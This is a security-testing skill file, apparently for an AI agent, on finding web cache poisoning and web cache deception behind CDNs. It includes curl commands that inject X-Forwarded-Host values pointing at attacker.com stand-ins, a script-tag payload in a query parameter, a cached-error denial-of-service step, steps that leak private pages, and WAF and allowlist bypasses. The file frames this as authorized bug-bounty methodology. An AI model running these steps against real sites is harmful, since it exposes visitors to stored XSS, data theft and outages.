---
name: hunt-cache-poison
description: 'Hunts web cache poisoning and web cache deception on sites fronted by a CDN or
  shared cache (Cloudflare, Fastly, Varnish, Akamai, CloudFront, Nginx). Web cache poisoning =
  an unkeyed input (a header or parameter that changes the response but is absent from the cache
  key) reflected into a cached response, so a malicious response is stored and served to every
  later visitor — XSS, redirect, or denial-of-service via a poisoned error/asset. Covers unkeyed-
  header probing (X-Forwarded-Host, X-Forwarded-Scheme/Proto, X-Host, X-Original-URL, Forwarded),
  cache-key analysis and cache-busters, Param Miner methodology, fat-GET / parameter cloaking,
  cached-error DoS, and DOM/JS poisoning via cached assets. Web cache deception = appending a
  static extension (.css/.jpg/.avif) to an authenticated dynamic path so the CDN caches private
  content for anyone. Includes cache-header inspection (X-Cache, Age, CF-Cache-Status, Vary) and
  Cache-Deception-Armor / extension-allowlist bypasses. Use when a CDN fronts the target, when a
  header is reflected into a cacheable response, or when probing whether private pages cache under
  a static-looking URL. Activates for X-Cache/Age/CF-Cache-Status headers, X-Forwarded-Host
  reflection, and ?cb= cache-buster testing.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- web-cache-poisoning
- web-cache-deception
- web-application
- unkeyed-input
- cache-key
- X-Forwarded-Host
- fat-GET
- param-miner
- CDN
- bug-bounty
- ATT&CK-T1190
- OWASP-A05
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1565.001
owasp:
- A05:2021-Security-Misconfiguration
related_skills:
- hunt-host-header
- hunt-xss
- hunt-open-redirect
---
# Hunt: Web Cache Poisoning & Deception

## When to Use

Use this skill when a shared cache or CDN sits in front of the target. Two attack families:

- **Web cache poisoning** — an *unkeyed input* (a header or parameter that influences the
  response but is **not** part of the cache key) is reflected into a cacheable response. You send
  the malicious request once; the cache stores it and serves it to every subsequent visitor —
  turning a self-only reflection into stored XSS, an open redirect for all, or a DoS via a cached
  broken asset/error.
- **Web cache deception (WCD)** — you trick the CDN into caching a *private, authenticated* page
  under a static-looking URL (`/account/profile.css`), then fetch it unauthenticated and read
  another user's data.

Priority signals: a CDN is present (`Age`, `X-Cache`, `CF-Cache-Status`, `Via`), responses
reflect request headers/params into the body, and the framework normalizes `/path.css` → `/path`.

**Authorization:** only test targets covered by an explicit, written engagement scope. Cache
poisoning affects **every visitor** of the poisoned URL — keep the poisoned payload benign (a
unique harmless canary, not real XSS against users), prefer low-traffic / cache-busted URLs while
proving the mechanism, and note the TTL so the engagement team can flush the entry afterward.

## Prerequisites

- A proxy (Burp/ZAP) and `curl` for header control and clean second-client fetches.
- **Burp Param Miner** for automated unkeyed-header/parameter discovery.
- A second vantage point (incognito, a different IP/VPN, or a clean curl) to prove the poison is
  served to *someone else*.
- For WCD: an authenticated session cookie plus an unauthenticated client.

## The Second-Visitor Gate (read first — non-negotiable)

**Reflection is not poisoning. A second, unauthenticated client receiving your payload from the
cache is.** This is the grounding discipline: if only your own browser sees the effect, the cache
may not be storing it and the finding is not real.

**NOT confirmation:**
- The injected header/param is reflected in *your* response — that is reflection; the response
  may be uncacheable or keyed.
- `X-Cache: MISS` on your poisoning request — nothing was stored yet.
- The payload appears only when *you* resend the malicious header.

**IS confirmation:**
- A **clean request** (no malicious header, ideally from a different IP/incognito) returns the
  payload, with `X-Cache: HIT` / a rising `Age`.
- For WCD, an **unauthenticated** fetch of the static-looking URL returns the victim's private
  content.

**Workflow:** map the cache → find an unkeyed input → poison with a cache-buster first (prove
mechanism without harming the live key) → then prove on the real key with a clean second-client
fetch. No second-visitor hit ⇒ retract.

## Workflow

### Step 1 — Map the cache infrastructure
Identify the cache and whether a URL is cached (send twice; a rising `Age` / `X-Cache: HIT`
confirms storage):
```bash
curl -sI "https://target.com/page" | grep -iE "age|x-cache|cf-cache-status|via|cache-control|surrogate-control|x-served-by"
curl -sI "https://target.com/page" | grep -iE "age|x-cache|cf-cache-status"   # Age increments ⇒ cached
```
Indicators: `X-Cache: HIT/MISS`, `CF-Cache-Status: HIT`, `Age: <nonzero>`, `Via: 1.1 varnish /
cloudfront / fastly`, `Cache-Control: public, max-age=...`.

### Step 2 — Discover unkeyed inputs
Vary one input at a time behind a **cache-buster** so you test a fresh key. Append `?cb=$RANDOM`;
do **not** rely on a client `Cache-Control: no-cache` — per RFC 7234 that requests revalidation,
not skip-storage, and Cloudflare/Fastly/Akamai generally ignore it:
```bash
curl -s -H "X-Forwarded-Host: canary-$RANDOM.attacker.com" "https://target.com/page?cb=$RANDOM" | grep -i attacker.com
```
High-signal header candidates (Param Miner "Guess headers" automates this):
```
X-Forwarded-Host   X-Host   X-Forwarded-Scheme   X-Forwarded-Proto
X-Original-URL     X-Rewrite-URL   Forwarded   X-Forwarded-Server
X-HTTP-Host-Override   X-HTTP-Method-Override   True-Client-IP
```
Check the response `Vary` — if it lists your header, it is **keyed** and not poisonable.

### Step 3 — Prove poisoning (the Gate)
Once an unkeyed header reflects into a cacheable response, poison the real key and confirm a clean
fetch returns it:
```bash
URL="https://target.com/page"
curl -s -H "X-Forwarded-Host: evil.attacker.com" "$URL" >/dev/null   # 1) send poison
# 2) wait for store, then 3) fetch clean from a different client/incognito:
curl -s "$URL" | grep -i "evil.attacker.com"                         # payload present ⇒ poisoned
curl -sI "$URL" | grep -iE "x-cache|age"                             # expect HIT / rising Age
```
Where the reflected host/scheme lands decides impact: `<script src>` / canonical → stored XSS or
resource hijack; `Location`/redirect → mass open redirect; CSP → policy downgrade.

### Step 4 — Web cache deception (private page → static URL)
Append a static extension to an authenticated dynamic endpoint; if the origin still serves the
private page and the CDN caches it by extension, an unauthenticated fetch leaks it:
```bash
# authenticated request to a static-looking variant
curl -s -b "session=YOUR_SESSION" "https://target.com/account/profile.css" -o /dev/null -w "%{http_code}\n"
# then, from a clean/unauth client, retrieve the cached private content:
curl -s "https://target.com/account/profile.css" | grep -i "email\|api_key\|balance"
```
WCD path variants to test: `/account/profile.css`, `/dashboard/settings.jpg`,
`/affiliate-link/target.js`. Root cause: frameworks (Rails/Express) normalize
`/account/settings.css` → `/account/settings` and serve the same response, while the CDN sees
`.css` and caches aggressively.

### Step 5 — Cached-error DoS
Poison a cached asset with a malformed header so the cache stores a broken/error response served
to everyone:
```bash
curl -sI -H "X-Forwarded-Host: aaaaaaaaaaa.invalid" "https://target.com/js/app.js"   # trigger error
curl -sI "https://target.com/js/app.js" | grep "HTTP/"                               # clean req returns cached error ⇒ DoS
```

### Step 6 — Fat-GET / parameter cloaking
When the cache keys on the query string but the backend also reads body params (or duplicates),
smuggle an unkeyed parameter:
```bash
# query param reflected then cached:
curl -s 'https://target.com/page?utm_source=x"><script>CANARY</script>' >/dev/null
curl -s 'https://target.com/page' | grep -i CANARY     # clean fetch returns injected param ⇒ poisoned
# fat-GET: send a body on a GET so the cache ignores the param the backend honors
```

### Step 7 — Measure blast radius & TTL
Extract `Cache-Control: max-age` and `Age` to compute the poison window, and determine scope —
global CDN edge (worldwide), regional PoP, or single origin. This drives severity and tells the
team how long the entry persists / where to flush.

## Payload / Bypass Reference

```
# Cache detection      Age (rising)  X-Cache: HIT  CF-Cache-Status: HIT  Via: varnish/cloudfront/fastly
# Unkeyed probe        -H "X-Forwarded-Host: canary.attacker.com" "URL?cb=$RANDOM"  (cache-buster!)
# Keyed check          response Vary lists the header ⇒ NOT poisonable
# Poison proof         send header → clean fetch (diff IP) returns payload + X-Cache: HIT
# WCD                  authed GET /account/profile.css → unauth GET same URL returns private content
# Cached-error DoS     malformed X-Forwarded-Host on /js/app.js → cached error served to all
# Fat-GET              GET with a body param the cache ignores but the backend processes
# --- bypasses ---
# WAF on poison header X-Host · X-Forwarded-Server · X-HTTP-Host-Override · Forwarded: host=evil.com
# encoding/case        X-Forwarded-Host: evil%2ecom · x-forwarded-host · X-FORWARDED-HOST
# Cache-Deception-Armor obscure extension off the allowlist (.avif bypassed Cloudflare's list)
# short TTL            automate re-poison ahead of expiry; target PoPs with longer default TTLs
```

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show a **second, unauthenticated client** receiving the
   poisoned response (or private content via WCD), with `X-Cache: HIT` / rising `Age`. Your own
   browser seeing the effect is not sufficient.
2. **What does the victim lose?** Stored XSS hitting every visitor? Mass open redirect? Private
   account data via WCD? Site-wide DoS via a cached broken asset? Quantify the blast radius
   (global edge vs single PoP) and the TTL window.
3. **Reproducible in 10 minutes from scratch?** URL still cached, input still unkeyed, the clean
   second-client fetch returns the payload reliably within the TTL, and a second person can follow
   the steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Cache key** | The set of request components (method, path, some headers/params) the cache uses to index a stored response |
| **Unkeyed input** | A header/param that changes the response but is absent from the cache key — the poisoning primitive |
| **Cache-buster** | A unique `?cb=` value that lands on a fresh key so you test reflection without poisoning the live entry |
| **Vary** | Response header declaring which request headers are part of the key — if it lists your input, it's keyed |
| **Web cache deception** | Tricking the CDN into caching a private authenticated page under a static-looking URL |
| **Fat-GET** | A GET carrying a body/duplicate param the cache ignores but the backend honors |
| **Blast radius** | The scope of a poisoned entry — global CDN edge, regional PoP, or single origin |

## Tools & Systems

- **Burp Param Miner** — automated discovery of unkeyed headers and parameters
- **curl** — header control, `Age`/`X-Cache` inspection, and clean second-client fetches
- **Burp / ZAP** — reflect-and-trace inputs into cacheable responses
- **A second IP / incognito / VPN** — the only way to prove a *different* visitor gets the poison

## Common Pitfalls

- **Calling reflection poisoning.** Self-only reflection is not a finding — prove a second,
  unauthenticated client gets it from the cache (Second-Visitor Gate).
- **Relying on `Cache-Control: no-cache` to avoid harm.** It requests revalidation, not
  skip-storage, and major CDNs ignore it — use a `?cb=` cache-buster instead.
- **Missing `Vary`.** A reflected header that appears in `Vary` is keyed and unexploitable.
- **Overlooking WCD.** Private pages cached under `.css/.jpg/.avif` are a separate, high-impact
  class — test static-extension variants of authenticated endpoints.
- **Poisoning real users with live XSS.** Use a benign canary while proving the mechanism; note
  the TTL so the team can flush the entry.
- **Ignoring blast radius.** A poison limited to one PoP is far lower severity than a global-edge
  poison — measure scope and TTL before rating.

## Related Skills & Chains

- **hunt-host-header** — the source of most unkeyed inputs (reflected `X-Forwarded-Host`); that
  skill confirms Host reflection, this one weaponizes it through the cache.
- **hunt-xss** — a reflected value cached into `<script src>`/HTML becomes **stored** XSS served
  to every visitor; pair the two for full impact.
- **hunt-open-redirect** — a poisoned `Location`/redirect header turns a self-only redirect into a
  cache-wide one hitting all users.
- Pairs with Hannibal's recon that fingerprints the CDN (`Via`, `CF-Cache-Status`); this skill
  then probes the cache key for unkeyed inputs.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures (PortSwigger / James Kettle "Gotta Cache 'em All" research); see the source repo for
the full report citations.*
